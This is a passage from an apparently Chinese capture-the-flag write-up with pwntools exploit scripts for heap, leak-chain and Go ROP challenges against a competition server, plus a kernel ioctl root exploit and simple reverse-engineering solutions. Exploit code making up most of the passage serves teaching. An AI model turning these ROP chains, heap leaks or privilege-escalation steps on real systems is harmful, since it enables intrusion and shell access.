delete(1,3)
show()

sh.recvuntil(b'Box content:\n')
heap_leak=u64(sh.recv(8))
info(f'heap_leak:{hex(calc_heap(heap_leak))}')
heap_base=calc_heap(heap_leak)-0x970
info(f'heap_base:{hex(heap_base)}')
#debug()
key=u64(sh.recv(8))
info(f'key is: {hex(key)}')

next_addr=heap_base+0x820
malloc_hook=libc_base+0x2204A0
stack_leak=libc_base+libc.symbols['__environ']

victim_heap=heap_base+0xBC0

pal=p64(encrypt(victim_heap,next_addr))+p64(key)

victim_pal=p64(0)+p64(0x41)+p64(1)+p64(7)+p64(heap_base)+p64(0x10)+p64(0x10)+p64(stack_leak)+p64(0)+p64(0x111)

one_gadget=libc_base+0xebc85        #0xebc85  0xebc88  0xebce2  0xebd38   0xebd3f   0xebd43

#debug()
edit(pal)
info(f'the pal:{pal}')
info(f'the addr:{hex(victim_heap)}')

#debug()
add(1,1,16,16,p)
add(1,2,16,16,p)
add(1,3,16,16,p)
se(1,3)
#debug()
edit(victim_pal)
#debug()
se(1,7)
show()
sh.recvuntil(b'Box content:\n')
stack_addr=u64(sh.recv(6).ljust(8,b'\x00'))
info(f'stack_addr:{hex(stack_addr)}')
#debug()

ret_addr=stack_addr-2464+0x880
next_addr=heap_base+0x430
info(f'the ret_addr:{hex(ret_addr)}')
info(f'next_addr:{hex(next_addr)}')
se(1,3)
victim_pal=p64(0)+p64(0x41)+p64(1)+p64(7)+p64(heap_base)+p64(0x10)+p64(0x10)+p64(ret_addr)+p64(0)+p64(0x111)
edit(victim_pal)
se(1,7)
show()
sh.recvuntil(b'Box content:\n')
sh.recv(17)

code_base=u64(sh.recv(8))-0xDB6
info(f'code_base:{hex(code_base)}')
#debug()
syscall_ret=0x0000000000091316+libc_base
pop_rdi_ret=0x000000000002a3e5+libc_base
pop_rax_pop_rbx_pop_rbp_ret=0x0000000000147d18+libc_base
pop_rdx_pop_rcx_pop_rbx_ret=0x0000000000108b03+libc_base         #pop rdx; pop rcx; pop rbx; ret;
system = libc_base+libc.symbols['system']
ret_addr=0x01a+code_base

pop_rbp_ret=0x000000000000293+code_base
binsh_addr=libc_base+0x00000000001d8698

info(f'one_gadget:{one_gadget}')
#pal=p64(pop_rax_pop_rbx_pop_rbp_ret)+p64(0x3B)+p64(binsh_addr)+p64(0x1)+p64(pop_rdx_pop_rcx_pop_rbx_ret)+p64(0)*2+p64(binsh_addr)+p64(syscall_ret)
pal=p64(pop_rdi_ret)+p64(binsh_addr)+p64(ret_addr)+p64(system)
edit(pal)
show()
#debug()
sla(b'> ',b'aaa')

#debug()
sh.interactive()
```

## leak_chain

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  char v4; // [rsp+6h] [rbp-Ah]
  char v5; // [rsp+7h] [rbp-9h]
  const char **buf; // [rsp+8h] [rbp-8h]

  init(argc, argv, envp);
  read_flag();
  warmup_heap();
  buf = (const char **)create_user();
  v4 = 0;
  while ( v4 != 1 )
  {
    printf("What is your name? ");
    read(0, buf, 0x28uLL);
    printf("Hello %s!\n", (const char *)buf);
    puts("Let me tell you something about yourself! :3");
    puts(buf[4]);
    printf("Continue? (Y/n) ");
    v5 = getchar();
    if ( v5 == 110 || v5 == 78 )
      v4 = 1;
  }
  puts("Boom! Boom, boom, boom! I want YOU in my room!");
  destroy_user(buf);
  return 0;
}
```

他的漏洞点很容易看出，就是一个指针读取和指针指向的内容的读取，puts的参数是字符串的地址

而flag就在bss段上，因此要间接泄露到flag的地址上

以为之前的warm_heap显然一个unsortedbin的泄露，因此libc泄露

泄露思路：

heap基址->libc基址->stack基址->bss基址

注意本stack和上题用的是同一种方法(__environ)

就成功获得flag了

exp

```python
from pwn import*
#sh=process('./leak_chain')
#context.log_level='debug'
sh=remote("114.116.233.171", 10003)
libc = ELF('/home/bamboo/glibc-all-in-one-master/libs/2.35-0ubuntu3.6_amd64/libc.so.6')

sla = lambda x,y : sh.sendlineafter(x,y)
sa  = lambda x,y : sh.sendafter    (x,y)
ru  = lambda x   : sh.recvuntil    (x)
al  = lambda x   : sh.sendline     (x)

def debug():
    gdb.attach(sh)
    pause()

sh.sendline(b'A' * 32)
sh.recvuntil(b'Hello ')
sh.recvuntil(b'\n')
heap_leak = (b'\x00' + sh.recvuntil(b'!\n')[:-2]).ljust(8, b'\x00')
heap_leak = u64(heap_leak)
info(f'heap leak: {hex(heap_leak)}')

libc_addr = heap_leak + 0x110
sh.sendafter(b'Continue?', b'Y')
sh.sendafter(b'name', b'A' * 32 + p64(libc_addr))
sh.recvuntil(b':3\n')
libc_leak = u64(sh.recv(6).ljust(8, b'\x00'))
print("libc_addr====>",hex(libc_leak))

libc.address = libc_leak - 2208601

stack_addr = libc.symbols['__environ']
sh.sendafter(b'Continue?', b'Y')
sh.sendafter(b'name', b'A' * 32 + p64(stack_addr))
sh.recvuntil(b':3\n')
stack_leak = u64(sh.recv(6).ljust(8, b'\x00'))
print("stack_addr===>",hex(stack_addr))
#debug()

r_addr = stack_leak - 0x150
print('r_addr===>',hex(r_addr))
#debug()
sh.sendafter(b'Continue?', b'Y')
sh.sendafter(b'name', b'A' * 32 + p64(r_addr))
sh.recvuntil(b':3\n')
r_leak = u64(sh.recv(6).ljust(8, b'\x00'))
print('r_leak====>',hex(r_leak))
#debug()

flag_addr=r_leak+0x2d1e+36
print('flag_addr===>',flag_addr)
sh.sendafter(b'Continue?', b'Y')
sh.sendafter(b'name', b'A' * 32 + p64(flag_addr))
sh.recvuntil(b':3\n')
sh.interactive()
```

## gogo

本题逆向难度很大，但是找对方法很重要

![image-20240406213809528](./images/22.webp)

只需要通过cyclic找到偏移，就可以构造rop链getshell啦

当然构造也是一个难点

```python
from pwn import*
#context.log_level='debug'
#sh=process('./go_start')
sh=remote('114.116.233.171',10005)
elf=ELF('./go_start')

buf=208*b'a'

pop_rax_pop_rbp_ret=0x00000000004042d1
pop_rbp_ret=0x0000000000401031
pop_rbx_ret=0x0000000000446c41
pop_rcx_ret=0x0000000000412ac3
ret=0x0000000000401032
pop_rdx_ret=0x000000000040e0a9

mov_rdi_rcx_add_rsp_40_pop_rbp_ret=0x0000000000450f4f
mov_rax_8_rcx_ret=0x000000000042ee0e  #mov qword ptr [rax + 8], rcx ; ret

syscall=0x0000000000463c49     # syscall
moc_rsi_rcx_add_rsp_20_pop_rbp_ret=0x0000000000457c44   #mov rsi, rcx; mov r8, rdi; add rsp, 0x20; pop rbp; ret;
mov_rdx_rax_add_rsp_10h_pop_rbp_ret=0x00477d25

#gdb.attach(sh,'b *0x00403366')
#pause()
rop=buf
rop+=p64(pop_rcx_ret)
rop+=p64(0x68732f6e69622f)
rop+=p64(pop_rax_pop_rbp_ret)
rop+=p64(elf.bss()-8)
rop+=p64(0)                #rbp
rop+=p64(mov_rax_8_rcx_ret)
rop+=p64(pop_rcx_ret)
rop+=p64(elf.bss())
rop+=p64(mov_rdi_rcx_add_rsp_40_pop_rbp_ret)
rop+=p64(0)*9

rop+=p64(pop_rax_pop_rbp_ret)
rop+=p64(0)*2
rop+=p64(mov_rdx_rax_add_rsp_10h_pop_rbp_ret)
rop+=p64(0)*3
rop+=p64(pop_rax_pop_rbp_ret)
rop+=p64(0x3b)
rop+=p64(0)
rop+=p64(pop_rbx_ret)
rop+=p64(0)
rop+=p64(pop_rcx_ret)
rop+=p64(0)
rop+=p64(moc_rsi_rcx_add_rsp_20_pop_rbp_ret)
rop+=p64(0)*5
rop+=p64(syscall)   #    syscall
print(rop)
#gdb.attach(sh)
#pause()
sh.recvuntil(b'would you like to play with me ?\n')
sh.sendline(rop)
sh.interactive()
```

不太娴熟，所以长了一点。。。

## 签到

如题，知道kernel便很简单

```c
__int64 __fastcall hello_ioctl(file *file, unsigned int cmd, unsigned __int64 arg)
{
  __int64 v3; // rdx
  __int64 v5; // rax

  _fentry__(file, cmd, arg);
  if ( v3 != 0x666 || cmd != 0xDEADBEEF )
    return 0LL;
  v5 = prepare_kernel_cred(0LL);
  commit_creds(v5);
  return 0LL;
}
```

只需要达到两个条件，就能成功root了，v3是rdx，所以arg是v3

因此只要传入

```c
ioctl(fd,0xDEADBEEF,0x666); //就root了
```

exp

```c
#include <stdio.h>
#include <fcntl.h>
#include <stdlib.h>

int main(int argc, char **argv, char *envp)
{
    int dev_fd;
    dev_fd=open("/dev/hello",0x666);
    ioctl(dev_fd,0xDEADBEEF,0x666);
    system('/bin/sh');
    return 0;
}
```

# Re

## 签到1

塞ida32里 shift+F12

![image-20240406214437757](./images/23.png)

## 签到2

```c
int __cdecl main_0(int argc, const char **argv, const char **envp)
{
  char v4; // [esp+0h] [ebp-148h]
  size_t i; // [esp+D0h] [ebp-78h]
  char Str1[104]; // [esp+DCh] [ebp-6Ch] BYREF

  __CheckForDebuggerJustMyCode(&unk_41C029);
  sub_411037("%s", (char)Str1);
  for ( i = 0; i < j_strlen(Str2); ++i )
    Str1[i] ^= i;
  if ( !j_strcmp(Str1, Str2) )
    sub_4110DC("WOW,YOU_ARE_RIGHT!", v4);
  else
    puts("WRONG!");
  system("pause");
  return 0;
}
```

![image-20240406214636169](./images/24.webp)

就是一个异或加密小程序

在vs里自己写一个反的

```c
#include<iostream>
#include<string>
#include<string.h>
using namespace std;

int main()
{
	char str2[] = "FBVE\x7FLRXAZUNM^WPG^@X5h";
	int len = strlen(str2);
	for (int i = 0; i < len; i++)
		cout << (char)(str2[i] ^ i);
	system("pause");
}
```

然后就

![image-20240406214710767](./images/25.webp)

## 逆向工程=软件工程

![image-20240406214753365](./images/26.webp)

一看这个就想到机器码就长这样，因此就觉得是一个elf文件，虽然checksec没check成功，估计是少一些关键的数据，把txt去掉塞ida里(记得把前面的话去掉，虽然不去掉txt也可以塞)

![image-20240406214942254](./images/27.webp)

就成功了
